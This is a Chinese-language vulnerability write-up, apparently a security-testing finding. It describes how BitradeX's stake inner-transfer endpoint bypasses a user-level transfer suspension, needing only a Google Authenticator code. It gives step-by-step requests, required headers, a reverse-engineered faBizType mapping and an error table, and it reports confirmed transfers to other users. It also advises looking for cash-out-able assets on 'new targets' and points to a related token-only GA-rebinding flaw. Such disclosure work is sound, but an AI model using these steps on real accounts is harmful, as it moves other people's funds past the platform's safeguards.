# BitradeX stake inner-transfer 绕过 fund 面用户级划转暂停（TRANSFER_005）

## 0. 结论

同一账户在 **fund/spot 域被标记「划转暂停」**（`POST /v1/spot/fund/balance/transfer` 回 `{"code":1,"msg":"TRANSFER_005"}`），
但 **stake 域的 `POST /v1/stake/inner-transfer` 不读取该风控状态**，只要求 `faResultId`（`faBizType=202`，**仅 Google Authenticator，无邮箱、无资金密码**），
即可把账户内 stake 侧 USDX 转给任意 uid，落账到收款方 **ECOLOGY 账户的 usdx 余额**。

本质：**风控状态按业务域实现、跨微服务未同步** —— 一个服务拒绝，另一个服务照样放行同一语义的资金操作。

## 1. 前置条件

1. 一条未过期的**普通用户** Bearer accessToken（受害/被暂停账户即可，不需管理员）。
2. 该账户的 **GA 种子**（能算 TOTP）；不需要邮箱验证码、不需要资金密码。
3. 该账户在 stake 服务有可转余额（本例 USDX）。
4. 该账户在 fund 面处于用户级划转暂停 —— 用 `TRANSFER_005` 做**对照基线**，这是判定"绕过"而不是"正常转账"的关键。
5. 直连 `https://app.bitradex.ai`；本机有代理必须绕开（`requests(trust_env=False)` / `urllib.request.ProxyHandler({})`），否则可能拿到伪造 502 空体。

## 2. 通用请求头（缺一不可）

```http
Authorization: Bearer <TOKEN>
token: <TOKEN>
check_agent: app_traffic
device: app
lang: en
client-lang: en
Content-Type: application/json
Accept: application/json
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148
```

> **重要：stake inner-transfer 不能带 `user-id` 头**（带了直接 499 Illegal request）。

## 3. 复现步骤

### Step 1 基线：付款方 stake 余额

```http
GET /v1/stake/stake/balances HTTP/1.1
```

```json
{"code":0,"data":{"assets":[{"currency":"usdx","availableAmount":"12749.66044899196404262"}]}}
```

同时记录收款方（需其 token）：

```http
GET /v1/spot/balance/balance/type?bizType=ECOLOGY&currency=usdx
→ {"code":0,"data":{"bizType":"ECOLOGY","currency":"usdx","availableAmount":"94.47234538"}}
```

### Step 2 对照：确认 fund 面风控确实生效（阴性对照，不能省）

```http
POST /v1/spot/fund/balance/transfer HTTP/1.1

{"from":"ECOLOGY","to":"SPOT","currency":"usdt","amount":0.0001,"bizId":"<任意uuid>"}
```

```json
{"code":1,"msg":"TRANSFER_005"}
```

> 这是用户级「划转暂停」，与金额无关。`amount=0.0001` 是**无损探针**。

### Step 3 自铸 faResultId（faBizType=202 = STAKE_INNER_TRANSFER）

```http
GET /v1/user/fa/getFaCheckItem?faBizType=202
→ {"code":0,"data":{"faCheckId":"<FA_CHECK_ID>","faItems":[{"validateItemType":2}]}}
```

`validateItemType:2` = 仅 GA。**没有邮箱项、没有资金密码项。**

```http
GET /v1/user/fa/getFaResult?faCheckId=<FA_CHECK_ID>&faBizType=202&googleCode=<TOTP>
→ {"code":0,"data":{"faResultId":"<FA_RESULT_ID>"}}
```

注意：`getFaCheckItem` 接受枚举名字符串（如 `STAKE_INNER_TRANSFER`），但 **`getFaResult` 只收整数**，传字符串回 500 `NumberFormatException: For input string: "STAKE_INNER_TRANSFER"`。TOTP 用响应头 `Date` 对齐服务器时间。

faBizType 映射（从 App stake 前端 app.js 逆出，实测确认）：

| 值 | 枚举 |
|---|---|
| 201 | STAKE_EXCHANGE |
| 202 | STAKE_INNER_TRANSFER |
| 203 | STAKE_SUBSCRIBE |

### Step 4 绕过：走 stake 划转

```http
POST /v1/stake/inner-transfer HTTP/1.1

{"amount":1,"receiver":"<收款方uid>","faResultId":"<FA_RESULT_ID>"}
```

```http
HTTP/1.1 200
{"code":0,"data":{},"msg":"Success."}
```

参数约束：
- `amount` 最小 **1**（0.0001 回 `amount must be greater than or equal to 1`）
- `receiver` 是 **uid 字符串**（不是账号/邮箱/地址）
- 服务端校验顺序：`receiver` 非空 → `faResultId` 非空（先参后 fa）→ fa 校验 → 余额/最小额

### Step 5 双向对账（判成立的硬证据）

| 侧 | 请求 | 前后 |
|---|---|---|
| 付款方 | `GET /v1/stake/stake/balances`（usdx） | 12749.66 → 12748.66 → 12747.66（两笔） |
| 收款方 B | `GET /v1/spot/balance/balance/type?bizType=ECOLOGY&currency=usdx` | 94.47234538 → **95.47234538（+1）** |
| 账单 | stake bill | `type=3`（内部转账），bill id 7526776965699371008，`relationId` 关联对方流水 |

收款方 B 的 bill id 7526776965699371008；另一笔 receiver=UID_C 的 bill id 7526776778205040640 / relationId 7526776778205040641，同样 `code:0`。

## 4. 判定标准

成立需同时满足：

1. fund 面 `POST /v1/spot/fund/balance/transfer` 回 `TRANSFER_005`（风控确实存在）；
2. 同一 token 的 `POST /v1/stake/inner-transfer` 回 `code:0`；
3. 付款方 stake 余额减少 = 收款方 ECOLOGY 余额增加（**双向回读对账**，不能只看返回码）。

**证伪条件**：inner-transfer 也回 `TRANSFER_005`，或收款方余额未增加 → 绕过不成立（该业务线已补校验）。

## 5. 失败原因对照表

| 现象 | 含义 / 处理 |
|---|---|
| `499 {"code":499,"msg":"Illegal request"}` | 带了 `user-id` 头，或缺少 `check_agent`/`device` 等客户端头 |
| `{"code":1,"msg":"TRANSFER_005"}`（inner-transfer 上） | 该业务线已同步风控，绕过不成立 |
| `faResultId: must not be blank` | 没做 Step 3（校验顺序：receiver 先于 faResultId） |
| `receiver: must not be blank` | body 里缺 receiver |
| `amount must be greater than or equal to 1` | amount < 1 |
| 500 `NumberFormatException: ... "STAKE_INNER_TRANSFER"` | getFaResult 传了字符串 bizType，改整数 202 |
| `401 Token expire.` | token 失效，换有效 token |
| 502 空体 | 本机代理污染，加 `--noproxy '*'` / `trust_env=False` |
| Next.js 404 | 打到了 `www.bitradex.ai` 前端，不是 app 网关 |

## 6. 影响边界（定级依据）

被搬运的 USDX 是**封闭记账币**，已逐条实测出口全灭：

- `GET /v1/spot/balance/public/specified-currencies` → usdx `id=2806`，`depositStatus=0 / withdrawStatus=0 / convertEnabled=0 / transferEnabled=0 / isChainExist=0`
- `GET /v1/spot/balance/public/currency/2806` → `data:[]`（无链、无网络、无最小额/手续费）
- `GET /v1/spot/wallet/withdraw/fee?currencyId=2806` → `CURRENCY_001`
- `POST /v1/spot/fund/balance/transfer` currency=usdx → `FUND_021`（不支持 fund 划转）
- `GET /v1/spot/market/public/symbol?symbol=USDX_USDT|USDX_USDC|USDX_USDN` → `SYMBOL_001`（无交易对）
- stake 无 redeem：`/v1/stake/stake/redeem`、`/v1/stake/redeem`、`/v1/stake/stake/usdx/redeem`、`/v1/stake/usdx/redeem` 全 404

→ 资产只能在平台内闭环（inner-transfer / 质押产品），**无法变现出平台**。故定 medium：**风控闸门被跨业务线绕开**，但实际资金损失受币种出口限制。
若目标存在「stake 侧可转出的真 USDT/质押收益」等可变现资产，同一原语的危害会升到 high/critical —— 打新目标时先查 stake 余额里有没有可用币种。

## 7. 横向复用要点

1. **通用判定范式**：交易所按业务域拆微服务（user / spot / stake / future / otc / invest），风控状态常只落在某一域。用「A 面同一语义操作被拒（TRANSFER_005 / 冻结码）」+「B 面同原语成功且双向对账」做对照，是这类"风控绕过"最稳的证明方式，比单看返回码可靠。
2. **faBizType=202 是零邮箱、零资金密码的 GA 自证通道**：凡 stake 域写操作（exchange/subscribe/inner-transfer）都能用它自铸 faResultId。拿不到 GA 种子时该原语不可用。
3. `GET /v1/spot/balance/public/specified-currencies` 可一次性拿全站币种 id + 提现/兑换/划转开关，是判断"某币能不能出平台"的最快口径（比逐币 fee 探测省事）。
4. `GET /v1/stake/stake/products` 暴露质押产品配比与剩余额度（如 BYB 质押 180 天 = 35% USDX + 65% USDT），可作为寻找可变现载体的入口。
5. 相关条目：本任务另有「app.bitradex.ai 仅持 token 静默重绑 GA（getGoogleSecret 回吐 TOTP 种子）」——那条是拿到 GA 种子的前置；「/v1/user/actuator/health 读 K8s 拓扑 + 风控 Kafka topic」可用于确认风控主题名。